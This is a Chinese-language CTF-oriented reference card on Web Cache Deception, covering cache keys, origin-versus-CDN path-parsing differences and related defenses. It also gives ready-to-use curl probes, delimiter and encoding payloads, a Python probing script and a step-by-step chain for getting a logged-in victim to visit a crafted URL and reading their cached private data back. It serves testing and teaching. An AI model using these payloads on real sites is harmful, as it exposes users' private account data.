---
title: Web 缓存欺骗（WCD）
categories: ["web"]
topics:
  - 缓存键
  - 扩展名缓存规则
  - CDN 缓存行为
  - Web Cache Deception
  - 路径规范化差异
  - 分隔符绕过
  - X-Cache 与 Age
signals:
  - X-Cache
  - Age
  - Cache-Control
  - CF-Cache-Status
  - X-Cache-Status
  - .css
  - web cache deception
load_when: 页面/接口回显用户私有数据、响应头出现 CDN 缓存标记，或题目涉及 bot、共享缓存、CDN 时加载。
---
# Web 缓存欺骗（WCD）

> **适用版本**: HTTP/1.1 与 HTTP 缓存语义（RFC 9111）；Cloudflare/Akamai/Fastly/CloudFront 等 CDN；Spring、Rails、OpenLiteSpeed、nginx 源站
> **最后更新**: 2026-11-29
> **覆盖**: 缓存键与规则、WCD vs WCP、扩展名/分隔符/点段差异、探测与利用、CDN 防护
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应头出现 `X-Cache: hit/miss/dynamic`、`CF-Cache-Status: HIT`、`X-Cache-Status`、`Age`、`Via`，说明链路中存在共享缓存。
- 个人页（`/my-account`、`/profile`、`/api/me`）返回邮箱、API key、订单等**私有数据**，且响应带 `Cache-Control: public` 或缺 `private/no-store`。
- 站点有 REST 风格路由（`/api/users/123/orders`），尾部追加路径仍返回同一资源。
- 静态资源由 CDN 加速，`.css/.js/.ico` 明显被缓存；动态页与静态资源同域。
- 题目给出「bot 会访问你提交的 URL」「受害者已登录」等前提，通常就是 WCD/WCP。

### 5 分钟检查清单

```bash
# 1) 找缓存标记
curl -s -D - -o /dev/null https://target.example/my-account | grep -i -E 'cache|age|via|vary'

# 2) 私有数据是否直接回显（带自己的会话）
curl -s -b 'session=...' https://target.example/my-account | head -20

# 3) 经典 WCD 试探：给动态页加静态后缀
curl -s -D - https://target.example/my-account/wcd.css -o /tmp/a
curl -s -D - https://target.example/my-accountx.css -o /tmp/b
grep -i 'x-cache\|age\|content-type' /tmp/a /tmp/b

# 4) 二次请求看是否命中（同一个 URL，别再改 query）
curl -s -D - https://target.example/my-account/wcd.css -o /dev/null

# 5) 抽象路径/点段探测（POST 通常不被缓存，用于观察源站）
curl -s -X POST https://target.example/aaa/..%2fmy-account
curl -s https://target.example/aaa/..%2fassets/js/app.js
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `X-Cache: hit` 且 body 是私有数据 | 高概率 WCD 已成立，可直接用无 Cookie 请求取回 |
| `Age` 增长、`Cache-Control: public, max-age=...` | 响应被共享缓存保存 |
| `Cache-Control: private/no-store`、`Vary: Cookie` | 正常防护；换路径/编码找缓存规则差异 |
| `/my-account.css` 返回 HTML 且被缓存 | 源站忽略后缀、缓存按后缀缓存 → 经典 WCD |
| `/my-account;foo.css` 返回 HTML | Spring matrix 分隔符差异 |
| `/my-account%00foo.js` 返回 HTML 且缓存 | 源站截断 `%00`、缓存不截断 |
| `/aaa/..%2fmy-account` 返回私有数据 | 源站做点段规范化，缓存可能不做 |

## 核心知识点

### 1. 缓存键与缓存规则

缓存键通常由 **scheme + host + path + query** 组成，部分 CDN 还包含 `Accept-Encoding`、`Vary` 指定的请求头、cookie（少见）。响应是否可缓存取决于：状态码（200/301/404 等可缓存）、`Cache-Control`（`public`、`max-age`、`s-maxage`、`no-store`、`private`）、`Expires`、`Vary`、`Set-Cookie`（很多 CDN 默认不缓存带 `Set-Cookie` 的响应）。

常见缓存规则（命中任一即缓存）：

- 扩展名：`.css`、`.js`、`.ico`、`.exe`、`.jpg`、`.png`、`.woff` 等。
- 目录前缀：`/static/`、`/assets/`、`/scripts/`、`/images/`。
- 固定文件名：`robots.txt`、`favicon.ico`、`sitemap.xml`。
- 后台配置的「Cache Everything」/Edge TTL：按状态码与 Content-Type 缓存动态页。

`Age` 表示响应在缓存中已存活的秒数；`X-Cache`/`CF-Cache-Status` 是厂商自定义命中标记。`Vary` 决定缓存键是否按请求头分裂——`Vary: Cookie` 基本阻断 WCD，`Vary: User-Agent` 则可能被绕过。

### 2. 源站路径映射 vs 缓存路径匹配

WCD 的根因是**缓存判断「这是静态资源」与源站判断「这是动态页面」所用的路径语义不一致**：

- 源站是「抽象路径」：REST 路由忽略多余尾段，`/api/orders/123/foo` 仍返回订单 123。
- 缓存是「文件路径」：只要路径以 `.css` 结尾（或落在 `/static/` 下）就缓存。
- 二者叠加：`/api/orders/123/wcd.css` 被缓存，但源站返回订单 JSON → 受害者的私有响应被存成公共静态文件。

典型源站差异：

| 源站/框架 | 路径语义 | 利用形态 |
| --- | --- | --- |
| Spring MVC | `;` 后为 matrix variable，不参与路由 | `/profile;foo.css` |
| Rails | `.` 后为 format，未知 format 回落到 HTML | `/profile.ico` |
| OpenLiteSpeed | `%00` 截断路径 | `/profile%00foo.js` |
| 通用 REST | 忽略尾部段 | `/user/123/profile/wcd.css` |

缓存侧还可能先解码 `%2f`、`%23`、`%3f` 再做规则匹配，而源站按原始路径解析；或缓存不做点段规范化、源站做（反之亦然）。这就是分隔符与编码 payload 的来源。

### 3. WCD 与 WCP 的区别

| 维度 | Web Cache Deception (WCD) | Web Cache Poisoning (WCP) |
| --- | --- | --- |
| 目标 | 窃取**受害者**的私有响应 | 向其他用户投递**攻击者构造**的响应 |
| 手段 | 骗缓存把动态响应存成静态资源 | 操纵缓存键/未键控输入，使恶意内容入缓存 |
| 受害者动作 | 访问攻击者构造的 URL（一次） | 无需访问特制 URL，访问正常页面即可中招 |
| 典型载体 | 扩展名、分隔符、点段差异 | `X-Forwarded-Host`、未键控 header、参数混淆 |
| 结果 | 攻击者用无 Cookie 请求读回私有数据 | 存储型 XSS、开放重定向、信息泄露 |

CTF 中若题目说「bot 登录后访问你的链接，把 flag 留在页面」，优先 WCD；若允许你控制缓存内容并让 bot 访问正常页面，优先 WCP。

### 4. 缓存欺骗的判定条件

同时满足才可利用：

1. 目标响应含受害者私有数据（或可越权数据），且**不因缺少受害者 Cookie 而变成登录页/空页**；
2. 缓存愿意保存该响应（状态码/`Cache-Control`/无 `Set-Cookie` 等条件满足）；
3. 存在一条 URL：**缓存按静态资源规则命中**，**源站按动态路由返回私有数据**；
4. 受害者会访问该 URL（bot/钓鱼/CSRF 式触发）；
5. 攻击者能在缓存过期前用**同一缓存键**取回。

失败时逐条排查：去掉 Cookie 是否仍返回数据（否则缓存的是登录页）、`Vary: Cookie` 是否存在、缓存 TTL 是否太短、CDN 是否因 `Set-Cookie` 拒缓存。

### 5. 检测缓存与源站差异的手法

- **测缓存**：同一 URL 连续请求两次，观察 `Age`/`X-Cache`；或先请求一次，再用无 Cookie 的「攻击者」请求复现。
- **测源站路径解析**：用 **POST**（多数缓存不缓存 POST）访问 `/aaa/..%2fmy-account`、`/my-account;foo`、`/my-account.ico`，看是否仍返回私有数据。POST 返回数据说明源站忽略/规范化了这些段。
- **测缓存路径匹配**：用一个已知静态资源（如 `/assets/js/app.js`）构造 `/aaa/..%2fassets/js/app.js`；若仍 200 且命中，说明缓存做了点段规范化或规则按解码后路径匹配。
- **测编码差异**：对同一逻辑路径分别用 `%2f`、`%2e`、`%23`、`%3f`、`%00` 组合，比较「源站是否返回私有数据」与「响应是否被缓存」两个维度。
- **确认缓存键**：改变 query、header、cookie，看命中是否变化；只在 query 变化仍命中，说明 query 不在键中。

## 攻击链与解题流程

### Step 1：确认私有数据与受害者会话

```bash
curl -s -b 'session=VICTIM' https://target.example/my-account | grep -i -E 'email|flag|api'
```

CTF 里通常由 bot 持有登录态；你需要的是「不带 Cookie 也能拿到同一响应」。若页面本身对未登录返回 302，先找不需要登录但含敏感信息的接口。

### Step 2：确认共享缓存

```bash
curl -s -D - -o /dev/null https://target.example/my-account
curl -s -D - -o /dev/null https://target.example/my-account
```

看 `X-Cache`、`Age`、`CF-Cache-Status`、`Cache-Control`。失败分支：完全无缓存头 → 可能没有 CDN；检查 `Server`、`Via`、题目是否另有代理层。

### Step 3：找「缓存命中 + 源站动态」的 URL

```bash
# 经典：REST 尾部追加静态文件
curl -s -D - https://target.example/my-account/wcd.css
# 分隔符探测
for p in 'my-account;wcd.css' 'my-account.ico' 'my-account%00wcd.js'; do
  curl -s -D - -o /tmp/body "https://target.example/$p" | grep -i -E 'HTTP/|x-cache|age'
  grep -o 'flag{[^}]*}' /tmp/body
done
```

命中条件：响应体含私有数据 + `X-Cache: hit`/`Age` 存在。失败分支：

- 返回登录页：换 target 页面，或先让 bot 访问建立会话；
- 未缓存：换扩展名/目录前缀，或改用点段 payload；
- WAF 拦截：编码变体（双重编码、大小写、`;` 变 `%3b`）。

### Step 4：触发受害者访问

构造最终 URL（必须是**缓存键与源站路径同一字符串**），发给 bot：

```text
https://target.example/my-account/wcd.css
```

若 bot 只允许同域/特定前缀，使用相对路径或目标站点内跳转。受害者加载后，响应以受害者身份生成并被缓存。

### Step 5：无 Cookie 取回

```bash
curl -s https://target.example/my-account/wcd.css
```

应在 body 中看到受害者数据/flag。失败分支：缓存已过期（重放触发）、`Vary: Cookie`（换路径或找不带 Vary 的端点）、缓存键被规范化成不同字符串（用与受害者完全相同的原始 URL）。

### Step 6：提取与验证

对比受害者访问前后的响应；用 `Age` 确认取的是缓存而非实时源站。若返回的是你自己请求产生的登录页，说明缓存的是**你的**响应，需让受害者先访问并确保你后续请求命中同一键。

## 常见变体与绕过

- **扩展名差异**：`/profile/wcd.css`（REST 尾段）、`/profile;wcd.css`（Spring matrix）、`/profile.ico`（Rails format 回落）、`/profile%00wcd.js`（OpenLiteSpeed 截断，Akamai/Fastly 不截断）。
- **编码分隔符**：`/profile%23wcd.css`、`/myaccount%3fwcd.css`——缓存按编码后路径匹配静态规则，转发前解码；源站按原始串解析。
- **点段规范化**：源站解析而缓存不解析 → `/static/..%2fprofile`；缓存解析而源站不解析 → `/profile%2f%2e%2e%2fstatic`，常需再叠加源站分隔符如 `/profile;%2f%2e%2e%2fstatic`。
- **文件名规则**：`/profile%2f%2e%2e%2findex.html`（缓存按 `index.html` 命中）。
- **目录前缀规则**：`/static/../profile`、`/assets%2f..%2fprofile`；注意 nginx/CDN 对 `..` 的处理不同。
- **query 不在缓存键**：URL 加 `?a=1` 仍命中同一缓存；可用 query 传参给源站，同时保持缓存键不变。
- **WCP 变体**：未键控 header（`X-Forwarded-Host`、`X-Original-URL`）注入重定向/XSS；与 WCD 区分，别混用 payload。
- **Cloudflare Cache Deception Armor**：校验 URL 扩展名与 `Content-Type`，不匹配则不加缓存；例外 `application/octet-stream`，图片扩展可能被规范化（如 `.jpg`→`image/webp`）。开启后经典 WCD 失效，需找规则例外或源站 `Cache-Control` 覆盖。

## 工具与脚本模板

### 批量探测分隔符/扩展名

```python
import requests
base = "https://target.example"
paths = ["/my-account/wcd.css", "/my-account;wcd.css", "/my-account.ico",
         "/my-account%00wcd.js", "/my-account%23wcd.css", "/my-account%3fwcd.css"]
for p in paths:
    r = requests.get(base + p, timeout=10)
    h = {k.lower(): v for k, v in r.headers.items()}
    cache = h.get("x-cache") or h.get("cf-cache-status") or h.get("x-cache-status") or "-"
    print(p, r.status_code, cache, h.get("age"), h.get("content-type", "")[:30], "flag{" in r.text)
```

### 用 POST 测源站路径解析（不被缓存干扰）

```bash
for p in '/aaa/..%2fmy-account' '/my-account;foo' '/my-account.ico'; do
  echo "== $p"
  curl -s -X POST "https://target.example$p" -b 'session=ATTACKER' | head -c 300
  echo
done
```

若 POST 也返回私有数据，说明源站忽略该段，GET 版本就有机会被缓存规则命中。缓存键可用 Python 脚本对比：同一路径换 query/header 后 `Age` 是否延续，延续说明该字段未进键。

### Burp / 插件

- Burp Repeater 手动改路径，观察 `X-Cache`；Repeater 的「Send group in parallel」可测竞态。
- **Web Cache Deception Scanner**（Burp BApp）：自动枚举扩展名与分隔符，报告可缓存私有响应。
- `curl --path-as-is`：避免 curl 自己规范化 `..`，测试原始点段必须加。

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 看到 `Age` 就认为可 WCD | `Age` 只说明有缓存；必须确认缓存的是**受害者私有数据**且无 Cookie 可取回 |
| 把浏览器缓存当 CDN | 用不同客户端/禁用本地缓存；看 `X-Cache`/`CF-Cache-Status`，而非仅 `Age` |
| 忽略 `Vary: Cookie` | 检查响应头；若有，换端点或找缓存键未含 Cookie 的路径 |
| `curl` 自动规范化 `..` | 加 `--path-as-is`，并用原始编码（`%2f`、`%2e`） |
| 受害者 URL 与攻击者取回 URL 不同 | 缓存键必须完全一致；先用同一 URL 自测命中 |
| 把 WCP 当 WCD 打 | 若响应内容由你的请求决定（如反射 header），是 WCP；WCD 的内容来自受害者 |

## 进阶方向

- 多级缓存与缓存键差异：CDN + 反向代理 + 框架中间件，逐层构造。
- WCP 与 WCD 组合：先用 WCP 改缓存内容，再用 WCD 取私有响应。
- CDN 防护评估：Cache Deception Armor、Edge TTL、`Cache-Control` 覆盖、`Set-Cookie` 策略。

## 参考来源

- [PortSwigger: Web Cache Deception](https://portswigger.net/web-security/web-cache-deception) — 访问于 2026-11-29
- [PortSwigger Research: Gotta Cache 'em All](https://portswigger.net/research/gotta-cache-em-all) — 访问于 2026-11-29
- [PortSwigger: Web Cache Deception Scanner](https://portswigger.net/bappstore/7c1ca94a61474d9e897d307c858d52f0) — 访问于 2026-11-29
- [Cloudflare: Cache Deception Armor](https://developers.cloudflare.com/cache/cache-security/cache-deception-armor/) — 访问于 2026-11-29
- [RFC 9111: HTTP Caching](https://www.rfc-editor.org/rfc/rfc9111) — 访问于 2026-11-29
- [MDN: Cache-Control](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cache-Control) — 访问于 2026-11-29
- [PortSwigger: WCD delimiter lab list](https://portswigger.net/web-security/web-cache-deception/wcd-lab-delimiter-list) — 访问于 2026-11-29
